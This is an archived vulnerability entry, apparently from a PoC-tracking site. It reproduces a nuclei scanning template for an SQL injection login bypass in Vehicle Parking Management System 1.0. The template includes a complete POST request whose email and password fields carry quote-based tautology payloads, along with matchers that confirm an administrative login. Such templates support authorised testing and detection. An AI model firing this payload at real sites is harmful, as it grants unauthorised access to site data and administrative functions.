---
title: 'vpms-auth-bypass: Vehicle Parking Management System 1.0 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Vehicle Parking Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/vpms-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/ef6_sYeW2OKHyRT6hrWwx2SXK-4ap5brereA8x56jwL7xOuM4NHuXjWV_dy6KW2VOGkxgYzM1TSOca1vXQxbVR3JjcfR61lxRkofN96EI9NR2hPXZVTi0VyIoRpQA5Q
references:
- https://www.exploit-db.com/exploits/48877
- https://www.cvedetails.com/version/1920939/Code-projects-Vehicle-Parking-Management-System-1.0.html
- https://cve.imfht.com/intel/581846?lang=en
- https://www.codeant.ai/vulnerability-database/cve-2026-37345
- https://www.codeant.ai/vulnerability-database/cve-2026-37342
- https://github.com/mt-0505/cve-report/blob/main/sourcecodester/vehicle-parking-area-management-system/SQL-5.md
- https://www.exploit-db.com/exploits/48435
- https://vuldb.com/submit/462629
---

# vpms-auth-bypass: Vehicle Parking Management System 1.0 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ef6_sYeW2OKHyRT6hrWwx2SXK-4ap5brereA8x56jwL7xOuM4NHuXjWV_dy6KW2VOGkxgYzM1TSOca1vXQxbVR3JjcfR61lxRkofN96EI9NR2hPXZVTi0VyIoRpQA5Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Vehicle Parking Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Vehicle Parking Management System 1.0 contains a SQL injection vulnerability via the password parameter. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: vpms-auth-bypass

info:
  name: Vehicle Parking Management System 1.0 - SQL Injection
  author: dwisiswant0
  severity: critical
  description: Vehicle Parking Management System 1.0 contains a SQL injection vulnerability via the password parameter. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://www.exploit-db.com/exploits/48877
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: auth-bypass,edb,sqli,vuln

http:
  - raw:
      - |
        POST /login.php HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}/login.php
        Cookie: PHPSESSID=q4efk7p0vo1866rwdxzq8aeam8

        email=%27%3D%27%27or%27%40email.com&password=%27%3D%27%27or%27&btn_login=1

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "LAGOS PARKER"
          - "Login Successfully"
          - "location.href = 'index.php';"
        condition: and
        part: body

      - type: status
        status:
          - 200
# digest: 490a0046304402203105c27d01dc73618d30a35cef74a433d33154ccda763d577f33ad39c7ee28e602203a98a10e848b121564bce4a1a244344234d70c7fc8cec6ca3d8408bc24cbef7b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vpms-auth-bypass-vehicle-parking-management-system-1-0-sql-injection.yaml`](../../pocs/2025/2025_vpms-auth-bypass-vehicle-parking-management-system-1-0-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/vpms-auth-bypass.yaml
- https://www.exploit-db.com/exploits/48877
- https://www.cvedetails.com/version/1920939/Code-projects-Vehicle-Parking-Management-System-1.0.html
- https://cve.imfht.com/intel/581846?lang=en
- https://www.codeant.ai/vulnerability-database/cve-2026-37345
- https://www.codeant.ai/vulnerability-database/cve-2026-37342
- https://github.com/mt-0505/cve-report/blob/main/sourcecodester/vehicle-parking-area-management-system/SQL-5.md
- https://www.exploit-db.com/exploits/48435
- https://vuldb.com/submit/462629
